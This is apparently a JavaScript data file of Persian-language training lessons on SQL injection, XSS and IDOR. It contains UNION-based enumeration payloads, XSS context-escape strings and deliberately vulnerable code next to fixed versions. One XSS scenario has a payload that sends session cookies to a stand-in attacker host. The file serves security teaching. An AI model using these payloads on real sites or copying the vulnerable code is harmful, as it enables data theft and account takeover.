/* ==========================================================================
   CYBER HASHIRA ACADEMY — Rank 3: Practitioner Lessons
   OWASP Top 10, SQL Injection, Cross-Site Scripting (XSS), IDOR & Access Control
   ========================================================================== */

export const PRACTITIONER_LESSONS = [
  {
    id: 'lesson_sqli_inband_union',
    rank: 3,
    moduleId: 'mod_injection_vulns',
    titleFa: 'تزریق به پایگاه‌داده: تکنیک Union-Based و استخراج ساختاری داده',
    titleEn: 'SQL Injection: Union-Based Exploitation & Systematic Schema Enumeration',
    estimatedMinutes: 60,
    prerequisites: ['lesson_database_sql_models', 'lesson_http_internals'],
    objectivesFa: [
      'درک ریشه بنیادی آسیب‌پذیری تزریق SQL (تلفیق داده کاربر با دستور ساختاری مفسر SQL)',
      'تعیین دقیق تعداد ستون‌های کوئری با تکنیک `ORDER BY n` و `UNION SELECT NULL,...` ',
      'شناسایی انواع داده ستون‌ها و استخراج متادیتا از information_schema',
      'بررسی دفاع قطعی با Prepared Statements و پارامتریزه کردن کوئری'
    ],
    objectivesEn: [
      'Understand the fundamental root cause of SQLi: string concatenation in query parser',
      'Determine column counts accurately using ORDER BY and UNION SELECT NULL techniques',
      'Enumerate schema metadata via information_schema tables across modern DBMS engines',
      'Implement robust defense with parameterized queries / prepared statements'
    ],
    terminology: [
      { term: 'UNION Operator', defFa: 'عملگر SQL برای ترکیب نتایج دو یا چند دستور SELECT مجزا در یک مجموعه خروجی واحد' },
      { term: 'Information Schema', defFa: 'دیتابیس سیستمی استاندارد در SQL حاوی کاتالوگ تمام جداول، ستون‌ها و دسترسی‌های دیتابیس' },
      { term: 'Prepared Statement', defFa: 'کوئری از پیش کامپایل‌شده که پارامترهای کاربر را صرفا به عنوان داده و نه بخشی از دستور اجرایی تفسیر می‌کند' }
    ],
    contentFa: `
### ۱. ریشه فنی آسیب‌پذیری تزریق اس‌کیوال (SQL Injection)
آسیب‌پذیری SQLi زمانی رخ می‌دهد که داده‌های غیرمطمئن ارسالی از سمت کاربر، مستقیما از طریق الحاق رشته‌ای (String Concatenation) وارد متن کوئری مفسر دیتابیس شوند. در این حالت، مهاجم با تزریق کاراکترهای کنترلی نظیر کوتیشن (\`'\`)، خط فاصله دوبل (\`--\`) یا عملگرهای منطقی (\`OR 1=1\`)، سینتکس دستور را به نفع خود دگرگون می‌سازد.

### ۲. متدولوژی سیستماتیک حمله UNION-Based
برای اجرای یک حمله موفق UNION-Based، باید دو پیش‌شرط قطعی برقرار شود:
1. **تطابق تعداد ستون‌ها:** تعداد ستون‌های تزریق‌شده در دستور SELECT ثانویه باید دقیقا با تعداد ستون‌های کوئری اصلی برابر باشد.
2. **تطابق نوع داده (Data Types):** انواع داده‌های هر ستون در دو کوئری باید با یکدیگر سازگار باشند (مثلا ستون رشته‌ای در موقعیتی قرار گیرد که در صفحه نمایش داده می‌شود).

#### گام‌های استخراج:
- **گام ۱: تعیین تعداد ستون‌ها**
  \`\`\`sql
  ' ORDER BY 1-- -
  ' ORDER BY 2-- -
  ' ORDER BY 3-- - (خطای سرور هنگامی که ستون وجود ندارد)
  \`\`\`
- **گام ۲: یافتن ستون‌های متنی با NULL**
  \`\`\`sql
  ' UNION SELECT 'a', NULL, NULL-- -
  ' UNION SELECT NULL, 'a', NULL-- -
  \`\`\`
- **گام ۳: استخراج نسخه دیتابیس و نام کاربر**
  \`\`\`sql
  ' UNION SELECT version(), user(), NULL-- -
  \`\`\`
- **گام ۴: فهرست‌بندی جداول از information_schema**
  \`\`\`sql
  ' UNION SELECT table_name, NULL, NULL FROM information_schema.tables WHERE table_schema=database()-- -
  \`\`\`
    `,
    diagram: `
Developer Intended Query:
SELECT title, body FROM articles WHERE category = '$input'

Normal input: 'tech'
Result: SELECT title, body FROM articles WHERE category = 'tech'

Attacker input: ' UNION SELECT username, password_hash FROM users-- -
Resulting AST:
[SELECT title, body FROM articles WHERE category = '']
UNION
[SELECT username, password_hash FROM users] -- -'
    `,
    codeSnippet: `
# نمونه آسیب‌پذیر (Python/Flask + SQLite)
def get_user_bad(user_id):
    # خطر شدید: الحاق مستقیم رشته ورودی
    query = f"SELECT id, username, email FROM users WHERE id = '{user_id}'"
    return db.execute(query).fetchall()

# نمونه امن و اصلاح‌شده (Prepared Statement)
def get_user_secure(user_id):
    # پارامتریزه شده: مفسر SQL ورودی را صرفا به عنوان داده خالص پردازش می‌کند
    query = "SELECT id, username, email FROM users WHERE id = ?"
    return db.execute(query, (user_id,)).fetchall()
    `,
    securityScenario: `
**سناریوی تست نفوذ واقعی:** در یک پرتال دولتی، پارامتر \`cat_id\` در آدرس \`/products.php?cat_id=5\` به کوئری پایگاه داده متصل بود. تست‌کننده با تزریق \`5' UNION SELECT 1,schema_name,3 FROM information_schema.schemata-- -\` توانست نام تمامی پایگاه‌های داده سازمانی را از طریق خروجی نام محصول استخراج کند و در نهایت به جداول پرسنلی دسترسی پیدا کند (Severity: Critical / CVSS: 9.8).
    `,
    commonMistakes: [
      'استفاده از لیست سیاه (Blacklist) کلمات مانند فیلتر کردن کلمه SELECT یا UNION که با تکنیک‌هایی چون \`SeLeCt\` یا دابل انکودینگ دور زده می‌شوند.',
      'تصور اینکه استفاده از فریم‌ورک‌های ORM (مثل Sequelize یا Django ORM) به صورت خودکار ایمنی کامل در برابر متدهای خام نظیر \`raw()\` یا \`extra()\` ایجاد می‌کند.',
      'عدم مسدودسازی خطاهای تفصیلی دیتابیس (Verbose DB Errors) در محیط پروداکشن.'
    ],
    defensiveRecommendations: [
      'استفاده انحصاری و اجباری از Prepared Statements با متغیرهای مقید (Parameterized Queries).',
      'اعمال اصل حداقل دسترسی (Least Privilege) برای کاربر اتصال پایگاه‌داده وب‌سایت.',
      'غیرفعال‌سازی نمایش پیام‌های خطای خام پایگاه‌داده برای کاربران نهایی و لاگ کردن آنها در سیستم امن سرور.'
    ],
    knowledgeCheck: [
      {
        question: 'چرا کوئری‌های پارامتریزه شده (Prepared Statements) به طور ریشه‌ای مانع از SQL Injection می‌شوند؟',
        options: [
          'چون تمامی کاراکترهای خطرناک مانند کوتیشن را حذف می‌کنند',
          'چون ساختار دستوری کوئری پیش از دریافت ورودی کاربر کامپایل شده و ورودی صرفا به عنوان لیترال داده تفسیر می‌شود',
          'چون دیتابیس را به حالت فقط-خواندنی تغییر می‌دهند',
          'چون پکت‌ها را در سطح شبکه رمزنگاری می‌کنند'
        ],
        correctIndex: 1,
        explanation: 'در مکانیزم Prepared Statement، درخت گرامری کوئری در دیتابیس از پیش کامپایل می‌شود و داده‌های تزریقی هرگز نمی‌توانند منطق کوئری را بشکنند.'
      }
    ],
    practicalExercises: [
      'ورود به بخش آزمایشگاه عملی SQLi در سامانه و استخراج جدول کاربری با تکنیک UNION SELECT.'
    ],
    references: [
      { title: 'OWASP SQL Injection Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html' },
      { title: 'PortSwigger Web Security Academy - SQL Injection', url: 'https://portswigger.net/web-security/sql-injection' }
    ],
    completionCriteria: 'آشنایی عمیق با ساختار کوئری، پاسخ به کوییز و استخراج موفق داده در محیط آزمایشگاه.'
  },
  {
    id: 'lesson_xss_reflected_stored',
    rank: 3,
    moduleId: 'mod_client_side_attacks',
    titleFa: 'آسیب‌پذیری‌های اسکریپت‌نویسی بین سایتی (XSS): انواع بازتابی و ذخیره‌شده',
    titleEn: 'Cross-Site Scripting (XSS): Reflected, Stored & Execution Contexts',
    estimatedMinutes: 55,
    prerequisites: ['lesson_browser_same_origin', 'lesson_html_dom_model'],
    objectivesFa: [
      'تحلیل تفاوت‌های بنیادین میان Reflected XSS، Stored XSS و DOM-based XSS',
      'درک مفهوم کانتکست خروجی (HTML Body, Attribute, JavaScript Script Tag, Event Handlers)',
      'توسعه PoCهای ایمن و بدون تخریب جهت اثبات آسیب‌پذیری',
      'پیاده‌سازی مکانیزم‌های دفاعی Context-Aware Output Encoding و هدر CSP'
    ],
    objectivesEn: [
      'Differentiate between Reflected, Stored and DOM XSS execution mechanics',
      'Understand output contexts: HTML body, attribute values, script tags, event handlers',
      'Craft safe evidence proof-of-concept payloads for bug bounty reports',
      'Implement Context-Aware Output Encoding and Content Security Policy (CSP)'
    ],
    terminology: [
      { term: 'Stored XSS (پایدار)', defFa: 'تزریق کدهای مخرب در پایگاه داده یا سیستم ذخیره‌سازی سرور که در هر بار بازدید سایر کاربران اجرا می‌شود' },
      { term: 'Context-Aware Encoding', defFa: 'کدگذاری کاراکترهای خاص متناسب با موقعیت قرارگیری متغیر در سند HTML (مانند بدنه، صفت، یا تگ اسکریپت)' },
      { term: 'DOM Sink', defFa: 'یک تابع یا خصوصیت در جاوااسکریپت که مقدار ورودی را به عنوان کد اجرایی پردازش می‌کند (مانند eval یا innerHTML)' }
    ],
    contentFa: `
### ۱. کالبدشکافی آسیب‌پذیری XSS
آسیب‌پذیری Cross-Site Scripting زمانی پدید می‌آید که یک برنامه وب، داده‌های کنترل‌شده توسط کاربر را بدون کدگذاری (Encoding) یا اعتبارسنجی کافی در ساختار صفحه HTML بازمی‌گرداند. این رخداد به مفسر جاوااسکریپت مرورگر اجازه می‌دهد که ورودی متنی را به اشتباه به عنوان اسکریپت اجرایی تفسیر و اجرا کند.

### ۲. کانتکست‌های مختلف خروجی و روش‌های فرار
مهم‌ترین عامل در شناخت و مهار XSS، درک کانتکستی است که ورودی کاربر در آن قرار می‌گیرد:
1. **کانتکست بدنه HTML:** مثلا \`<div>Welcome, $username</div>\`
   - کاراکترهای کلیدی شکستن کانتکست: \`<script>\`, \`<img>\`, \`<svg>\`
2. **کانتکست صفت تگ (HTML Attribute):** مثلا \`<input type="text" name="q" value="$search">\`
   - کاراکترهای شکستن: کوتیشن \`"\` برای بستن صفت و افزودن Event Handler جدید نظیر \`" onfocus="alert(1)" autofocus="\`
3. **کانتکست کدهای جاوااسکریپت داخل تگ اسکریپت:** مثلا \`<script>let currentId = '$id';</script>\`
   - کاراکترهای شکستن: \`'; alert(1); //\` یا بستن مستقیم تگ با \`</script><img src=x onerror=alert(1)>\`
    `,
    diagram: `
Attacker                                 Victim Browser
   |                                            |
   | -- 1. Submit Stored Payload in Comment -> [Server DB]
   |                                            |
   |                                            | <-- 2. Victim views comment page
   |                                            |
   |                                     [Browser parses HTML]
   |                                     [Malicious script executes in Victim session!]
   | <-- 3. Exfiltrate Session/CSRF Token ------|
    `,
    codeSnippet: `
// نمونه پالایش نادرست (Blacklist)
function sanitizeBad(input) {
  // فیلتر کردن ضعیف تگ script به راحتی با حروف بزرگ یا تگ‌های svg/img دور زده می‌شود
  return input.replace(/<script>/gi, '');
}
// Payload bypass: <SCRIPT>alert(1)</SCRIPT> یا <img src=x onerror=alert(1)>

// راهکار استاندارد و دفاع عمیق (Context Encoding با توابع مدرن یا DOMPurify)
// در کلاینت:
const cleanHtml = DOMPurify.sanitize(userInput);
element.innerHTML = cleanHtml;

// یا ترجیحا انتساب به صورت متن خالص:
element.textContent = userInput;
    `,
    securityScenario: `
**سناریوی گزارش باگ بانتی (Stored XSS در پروفایل کاربری):** در یک سیستم مدیریت محتوای بزرگ، فیلد "درباره من" در پروفایل کاربر ورودی را بدون کدگذاری صفت ذخیره می‌کرد: \`<input value="[USER_INPUT]">\`. شکارچی باگی با تزریق \`" onmouseover="fetch('https://attacker.site/?c='+document.cookie)" id="p\` یک اسکریپت دائم مستقر کرد که به محض عبور موس کارشناس پشتیبانی روی پروفایل، سشن او را سرقت می‌کرد (Bounty Awarded: $3,500).
    `,
    commonMistakes: [
      'فیلتر کردن صرف کلمه <script> و غفلت از بیش از ۸۰ تگ HTML دیگر که قابلیت اجرای اسکریپت دارند.',
      'اعتماد به هدر X-XSS-Protection که در تمامی مرورگرهای مدرن منسوخ و حذف شده است.',
      'استفاده از کدگذاری HTML Entity برای متغیرهایی که درون کدهای جاوااسکریپت (\`<script>\`) قرار دارند.'
    ],
    defensiveRecommendations: [
      'استفاده از توابع امن اختصاصی برای قرار دادن متن نظیر \`textContent\` به جای \`innerHTML\`.',
      'استفاده از کتابخانه‌های معتبر ممیزی‌شده نظیر DOMPurify برای بخش‌هایی که پذیرش تگ‌های غنی مجاز است.',
      'تنظیم هدر سیاست امنیت محتوا (Content-Security-Policy) سخت‌گیرانه بدون unsafe-inline.'
    ],
    knowledgeCheck: [
      {
        question: 'اگر ورودی کاربر درون یک صفت HTML قرار گیرد (مثال: <input value="USER_INPUT">)، کدام کاراکتر برای خروج از کانتکست و تزریق Event Handler الزامی است؟',
        options: [
          'تگ باز <',
          'کاراکتر دابل کوتیشن " متناسب با بسته شدن صفت',
          'کاراکتر ستاره *',
          'کاراکتر سمی‌کالن ;'
        ],
        correctIndex: 1,
        explanation: 'برای خروج از مقدار صفت و افزودن صفت‌های جدید نظیر onerror یا onfocus، ابتدا باید صفت باز با کاراکتر کوتیشن متناظر بسته شود.'
      }
    ],
    practicalExercises: [
      'ورود به آزمایشگاه شبیه‌ساز XSS و ایجاد یک پی‌لود استاندارد alert(document.domain) در فرم جستجو.'
    ],
    references: [
      { title: 'OWASP Cross Site Scripting Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html' }
    ],
    completionCriteria: 'آزمون تایید درک کانتکست‌های XSS و اجرای آزمایشگاه عملی.'
  },
  {
    id: 'lesson_idor_bola_internals',
    rank: 3,
    moduleId: 'mod_broken_access_control',
    titleFa: 'ارجاع ناامن و مستقیم به اشیاء (IDOR) و شکست در مجوزدهی (BOLA)',
    titleEn: 'Insecure Direct Object Reference (IDOR) & Broken Object-Level Authorization (BOLA)',
    estimatedMinutes: 50,
    prerequisites: ['lesson_session_cookies', 'lesson_rest_api_auth'],
    objectivesFa: [
      'تحلیل آسیب‌پذیری شماره ۱ گزارش‌های OWASP API و وب: شکست در اعتبارسنجی مالکیت منبع',
      'شناسایی پارامترهای هدف در درخواست‌ها (URL Path, Query, JSON Body, Request Headers)',
      'بررسی تفاوت میان احراز هویت (Authentication) و اعتبارسنجی مجوز (Authorization)',
      'پیاده‌سازی مکانیزم کنترل دسترسی مبتنی بر نقش و مالکیت (RBAC & ABAC)'
    ],
    objectivesEn: [
      'Analyze the #1 flaw in modern APIs: Broken Object-Level Authorization (BOLA/IDOR)',
      'Pinpoint target parameters across paths, query strings, headers and JSON bodies',
      'Distinguish clearly between authentication validity and resource ownership verification',
      'Implement robust ownership checks at the data-access layer'
    ],
    terminology: [
      { term: 'BOLA (Broken Object Level Authorization)', defFa: 'نام استاندارد IDOR در فهرست ۱۰ آسیب‌پذیری برتر امنیت API سازمان OWASP' },
      { term: 'Indirect Reference Map', defFa: 'استفاده از کلیدهای تصادفی یا رفرنس‌های غیرمستقیم به جای افشای مستقیم کلیدهای اولیه عددی در اندپوینت‌ها' }
    ],
    contentFa: `
### ۱. مکانیسم رخداد آسیب‌پذیری IDOR / BOLA
این آسیب‌پذیری زمانی شکل می‌گیرد که برنامه در سمت سرور، شناسه‌ای را از کاربر دریافت کرده و منبع مربوط به آن شناسه را واکشی یا ویرایش می‌کند، بدون آنکه بررسی نماید آیا کاربر درخواست‌دهنده واقعا مالک قانونی یا مجاز آن شیء هست یا خیر!
مثال کلاسیک:
\`\`\`http
GET /api/v1/invoices/1042 HTTP/1.1
Host: billing.target.com
Authorization: Bearer <Victim_Token_User_55>
\`\`\`
اگر کاربر شماره ۵۵ بتواند با تغییر عدد \`1042\` به \`1043\` صورتحساب کاربر دیگری را مشاهده یا تغییر دهد، باگ قطعی BOLA وجود دارد.

### ۲. چرا اسکنرهای خودکار اغلب در کشف IDOR ناتوانند؟
اسکنرهای آسیب‌پذیری خودکار معمولا نمی‌توانند به درستی مفهوم "منطق کسب‌وکار" و مرزهای مالکیت بین دو کاربر معتبر را تفکیک نمایند. کشف IDOR نیازمند تست دستی روشمند با دو حساب کاربری در سطوح دسترسی یکسان (User A و User B) و آزمودن تعویض متقابل شناسه‌ها است.
    `,
    diagram: `
User A (Attacker, User ID: 101)                API Server
   |                                                |
   | --- GET /api/documents/999 (Owned by User B) -> |
   |                                                |
   |                                    [Checks Authentication: YES, User A is logged in]
   |                                    [Checks Authorization / Ownership: MISSING!]
   |                                                |
   | <-- 200 OK with User B's Private Document! ----|
    `,
    codeSnippet: `
# نمونه آسیب‌پذیر پایتون/جنگو
def get_user_document_bad(request, doc_id):
    # اشتباه بزرگ: واکشی مستقیم بدون فیلتر کردن مالکیت کاربر
    doc = Document.objects.get(id=doc_id)
    return JsonResponse({'content': doc.text})

# نمونه امن و اصلاح‌شده با کنترل صریح مالکیت (Access Enforcement)
def get_user_document_secure(request, doc_id):
    current_user = request.user
    # جستجوی شیء مشروط بر اینکه مالک آن کاربر جاری باشد
    try:
        doc = Document.objects.get(id=doc_id, owner=current_user)
        return JsonResponse({'content': doc.text})
    except Document.DoesNotExist:
        # در صورت عدم تطابق مالک، خطای 404 یا 403 برگردانید
        return JsonResponse({'error': 'Resource not found or unauthorized'}, status=404)
    `,
    securityScenario: `
**کشف باگ بانتی با ایمپکت بحرانی:** یک شکارچی باگ متوجه شد که در سیستم پشتیبانی یک صرافی رمزارز، اندپوینت \`POST /api/tickets/close\` شناسه تیکت را به صورت JSON می‌پذیرد: \`{"ticket_id": 8831}\`. با تغییر شناسه به شماره تیکت‌های کاربران دیگر، امکان بستن و درج پاسخ جعلی در تمامی تیکت‌های فعال صرافی فراهم بود (Severity: Critical / Bounty: $5,000).
    `,
    commonMistakes: [
      'تصور اینکه مخفی کردن شناسه در بدنه JSON به جای URL مانع از کشف آن می‌شود.',
      'تکیه بر شناسه هش‌شده ضعیف نظیر MD5(user_id) به جای اعمال منطق اعتبارسنجی در دیتابیس.',
      'بررسی مجوز کاربر صرفا در لایه رابط کاربری (UI) و عدم اعتبارسنجی مجدد در API بک‌اند.'
    ],
    defensiveRecommendations: [
      'اعمال اصل اعتبارسنجی مالکیت منبع در سطح کوئری دیتابیس در هر اندپوینت.',
      'استفاده از شناسه‌های غیرقابل حدس و تصادفی نظیر UUID v4 برای اشیاء حساس.',
      'طراحی آزمون‌های یکپارچگی خودکار (Integration Tests) که دسترسی متقاطع دو کاربر به منابع یکدیگر را ارزیابی کند.'
    ],
    knowledgeCheck: [
      {
        question: 'تفاوت کلیدی میان Authentication و Authorization در سناریوی آسیب‌پذیری IDOR چیست؟',
        options: [
          'احراز هویت بررسی می‌کند کاربر چه کسی است، در حالی که مجوزدهی بررسی می‌کند آیا این کاربر اجازه دسترسی به این شیء خاص را دارد یا خیر',
          'احراز هویت در دیتابیس انجام می‌شود اما مجوزدهی در کش سرور',
          'هر دو مفهوم یکسان هستند و تفاوتی ندارند',
          'احراز هویت تنها برای ادمین‌ها اعمال می‌شود'
        ],
        correctIndex: 0,
        explanation: 'در حملات IDOR کاربر کاملا لاگین شده و احراز هویت دارد، اما سرور فاقد اعتبارسنجی مجوز کاربر نسبت به شیء درخواستی است.'
      }
    ],
    practicalExercises: [
      'اجرای آزمایشگاه تعاملی IDOR در بخش آزمایشگاه‌ها و دستکاری شناسه پروفایل کاربر دیگر.'
    ],
    references: [
      { title: 'OWASP API Security Top 10 - API1:2023 Broken Object Level Authorization', url: 'https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/' }
    ],
    completionCriteria: 'درک دقیق مکانیزم کنترل دسترسی و اثبات موفقیت در سناریوی آزمایشی.'
  }
];
